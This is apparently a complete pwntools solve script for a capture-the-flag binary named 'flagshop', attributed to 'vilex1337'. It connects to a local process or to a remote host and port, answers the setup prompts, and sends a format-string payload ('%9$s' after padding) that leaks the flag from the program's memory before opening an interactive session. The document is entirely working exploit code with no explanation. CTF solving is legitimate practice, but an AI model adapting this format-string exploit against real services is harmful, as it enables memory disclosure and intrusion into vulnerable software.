from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./flagshop"
exe = ELF(_path)
_gad = ["bingad.txt", "libgad.txt"]

context.binary = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

chall = conn()

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    _sendline(b'Enter your username', b'vilex')
    _sendline(b'Enter your pronouns', b'vilex')
    _sendline(b'==========================================\n', b'1' * 50 + b'|%9$s')
    chall.recvuntil(b'|')
    _flag = (chall.recvuntil(b'}')).decode()
    print(_flag)
    check()

if __name__ == "__main__":
    main()
